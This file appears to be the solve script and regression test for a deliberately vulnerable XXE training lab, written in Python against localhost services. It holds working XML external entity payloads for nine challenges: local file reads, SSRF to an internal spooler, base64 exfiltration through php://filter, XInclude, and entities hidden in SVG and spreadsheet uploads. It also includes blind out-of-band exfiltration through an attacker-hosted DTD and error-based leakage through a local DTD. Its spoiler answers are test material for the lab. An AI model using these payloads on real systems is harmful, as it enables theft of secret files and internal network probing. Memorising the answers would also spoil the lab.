#!/usr/bin/env python3
"""Solves every challenge of the XXE lab the intended way, over HTTP only.

    python3 labs/xxe/tests/solve.py                 # all nine
    python3 labs/xxe/tests/solve.py bulk archive    # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import io
import os
import re
import socket
import sys
import time
import urllib.parse
import zipfile

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "xxe"
APP = os.environ.get("XXE_APP_URL", "http://127.0.0.1:8160")
EXPLOIT = os.environ.get("XXE_EXPLOIT_URL", "http://localhost:8161")
URLS = [APP, EXPLOIT]

web = Client(APP)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def send(tool, body, kind="application/xml"):
    """POST `body` to one of Paperjam's services, as the tool pages do."""
    data = body if isinstance(body, bytes) else body.encode()
    return web.request("POST", "/svc/" + tool, data=data, headers={"Content-Type": kind})


def flag_in(text, what):
    found = FLAG_RE.search(text)
    need(found, "no flag came back for %s: %s" % (what, text[:200].replace("\n", " ")))
    return found.group(0)


def doc(entity, body):
    """An XML document that declares the external entity &x; and uses it in `body`."""
    return '<?xml version="1.0"?>\n<!DOCTYPE r [<!ENTITY x SYSTEM "%s">]>\n%s' % (entity, body)


# 1 ---------------------------------------------------------------------------------------
def invoice():
    """The customer's name comes back in the answer. An entity can stand for a file."""
    probe = send("invoice", '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x "it expands">]><invoice><customer>&x;</customer></invoice>')
    need("it expands" in probe.text, "entities should be expanded in the answer")
    return flag_in(send("invoice", doc("file:///etc/paperjam/invoice/signing.key",
                                       "<invoice><number>1</number><customer>&x;</customer><total>1</total></invoice>")).text, "invoice")


# 2 ---------------------------------------------------------------------------------------
def status():
    """An entity can also stand for an address, and the request leaves from the server."""
    need("9171" in web.get("/about").text, "the about page should say where the spooler listens")
    return flag_in(send("status", doc("http://127.0.0.1:9171/", "<status><printer>&x;</printer></status>")).text, "status")


# 3 ---------------------------------------------------------------------------------------
def template():
    """The file is PHP: full of < and &, so it cannot be pasted into XML. Encode it on the way in."""
    target = "/srv/paperjam/template/mail.php"
    plain = send("template", doc("file://" + target, "<template><title>&x;</title><body>b</body></template>"))
    need("FLAG{" not in plain.text, "the PHP file should not come through as it is")
    encoded = send("template", doc("php://filter/convert.base64-encode/resource=" + target,
                                   "<template><title>&x;</title><body>b</body></template>"))
    found = re.search(r'Preview ready: "([A-Za-z0-9+/=]+)"', encoded.text)
    need(found, "expected the file in base64, got: %s" % encoded.text[:120])
    return flag_in(base64.b64decode(found.group(1)).decode(), "template")


# 4 ---------------------------------------------------------------------------------------
def stamp():
    """Only a note is ours, inside their document: no DOCTYPE possible. XInclude needs none."""
    refused = send("stamp", urllib.parse.urlencode({"note": '<!DOCTYPE r [<!ENTITY x "1">]>'}), "application/x-www-form-urlencoded")
    need("breaks the document" in refused.text, "a DOCTYPE in the middle of a document should be refused")
    note = '<xi:include parse="text" href="file:///etc/paperjam/stamp/seal.txt"/>'
    return flag_in(send("stamp", urllib.parse.urlencode({"note": note}), "application/x-www-form-urlencoded").text, "stamp")


# 5 ---------------------------------------------------------------------------------------
def logo():
    """An SVG is XML. So is the attack."""
    svg = doc("file:///etc/paperjam/logo/watermark.key",
              '<svg xmlns="http://www.w3.org/2000/svg" width="120" height="40"><title>&x;</title><rect width="120" height="40"/></svg>')
    return flag_in(send("logo", svg, "image/svg+xml").text, "logo")


# 6 ---------------------------------------------------------------------------------------
def quote():
    """A JSON API. Change the Content-Type and the old XML parser is still behind it."""
    ordinary = send("quote", '{"client": "Kestrel Books", "pages": 10, "paper": "A5"}', "application/json")
    need('"price_eur": 4.8' in ordinary.text, "the JSON API should answer with a price")
    xml = doc("file:///etc/paperjam/quote/pricing.key", "<quote><client>&x;</client><pages>10</pages><paper>A5</paper></quote>")
    return flag_in(send("quote", xml, "application/xml").text, "quote")


# 7 ---------------------------------------------------------------------------------------
def contacts():
    """A spreadsheet is a ZIP of XML files. Put the entity in the one the importer reads."""
    strings = doc("file:///etc/paperjam/contacts/crm.token",
                  '<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="2" uniqueCount="2">'
                  "<si><t>Name</t></si><si><t>&x;</t></si></sst>")
    workbook = io.BytesIO()
    with zipfile.ZipFile(workbook, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        archive.writestr("xl/workbook.xml", '<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>')
        archive.writestr("xl/sharedStrings.xml", strings)
    return flag_in(send("contacts", workbook.getvalue(),
                        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet").text, "contacts")


# 8 ---------------------------------------------------------------------------------------
def bulk():
    """Blind: the answer never changes. An external DTD makes the parser send the file to us."""
    quiet = send("bulk", doc("file:///etc/paperjam/bulk/queue.secret", "<batch><job>&x;</job></batch>"))
    need(quiet.status == 202 and "FLAG{" not in quiet.text, "the bulk importer should never show what it read")
    server = Client(EXPLOIT)
    server.post("/_/clear", headers={"Accept": "application/json"})
    dtd = ('<!ENTITY %% file SYSTEM "php://filter/convert.base64-encode/resource=/etc/paperjam/bulk/queue.secret">\n'
           '<!ENTITY %% wrap "<!ENTITY &#x25; send SYSTEM \'%s/x/bulk?d=%%file;\'>">\n%%wrap;\n%%send;\n' % EXPLOIT)
    saved = server.post("/_/save", {"path": "/evil.dtd", "body": dtd, "headers": "Content-Type: application/xml-dtd"},
                        headers={"Accept": "application/json"}).json()
    need(saved.get("ok"), "could not store the DTD on the exploit server")
    send("bulk", '<?xml version="1.0"?>\n<!DOCTYPE batch [<!ENTITY %% ext SYSTEM "%s/evil.dtd"> %%ext;]>\n<batch/>' % EXPLOIT)
    for hit in server.get("/_/state.json").json()["hits"]:
        if hit["uri"].startswith("/x/bulk?d="):
            return flag_in(base64.b64decode(urllib.parse.unquote(hit["uri"].split("=", 1)[1])).decode(), "bulk")
    raise AssertionError("the file never arrived at the exploit server")


# 9 ---------------------------------------------------------------------------------------
def archive():
    """Blind, and no network. But the parser's complaints come back, and a DTD that is already on
    the disk can be made to complain about a file name that contains the secret."""
    server = Client(EXPLOIT)
    server.post("/_/clear", headers={"Accept": "application/json"})
    outside = send("archive", '<?xml version="1.0"?>\n<!DOCTYPE invoice [<!ENTITY %% ext SYSTEM "%s/evil.dtd"> %%ext;]>\n<invoice/>' % EXPLOIT)
    need("FLAG{" not in outside.text and not server.get("/_/state.json").json()["hits"], "the archive should have no network access")
    payload = """<?xml version="1.0"?>
<!DOCTYPE invoice [
  <!ENTITY % local SYSTEM "file:///usr/share/paperjam/dtd/invoice.dtd">
  <!ENTITY % currencies '
    <!ENTITY &#x25; file SYSTEM "file:///etc/paperjam/archive/vault.key">
    <!ENTITY &#x25; wrap "<!ENTITY &#x26;#x25; fail SYSTEM &#x27;file:///nowhere/&#x25;file;&#x27;>">
    &#x25;wrap;
    &#x25;fail;
  '>
  %local;
]>
<invoice><number>1</number><customer>c</customer><total>1</total></invoice>"""
    return flag_in(send("archive", payload).text, "archive")


CHALLENGES = [
    ("invoice", invoice), ("status", status), ("template", template), ("stamp", stamp), ("logo", logo),
    ("quote", quote), ("contacts", contacts), ("bulk", bulk), ("archive", archive),
]


# What must NOT work: each service runs under its own account and only reads its own files.
def isolation():
    problems = []
    for path in ("/etc/paperjam/logo/watermark.key", "/etc/paperjam/archive/vault.key", "/etc/paperjam/spool/admin.pin",
                 "/var/lib/websec/seed/archive"):
        answer = send("invoice", doc("file://" + path, "<invoice><number>1</number><customer>&x;</customer><total>1</total></invoice>"))
        if "FLAG{" in answer.text:
            problems.append("the invoice service can read %s" % path)
    spooler = send("invoice", doc("http://127.0.0.1:9171/", "<invoice><number>1</number><customer>&x;</customer><total>1</total></invoice>"))
    if "FLAG{" in spooler.text:
        problems.append("the invoice service can talk to the print spooler")
    if not os.environ.get("WEBSEC_HARNESS"):
        for port in (9162, 9170, 9171):
            probe = socket.socket()
            probe.settimeout(2)
            try:
                probe.connect(("127.0.0.1", port))
                problems.append("internal port %d is reachable from outside the lab" % port)
            except OSError:
                pass
            finally:
                probe.close()
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
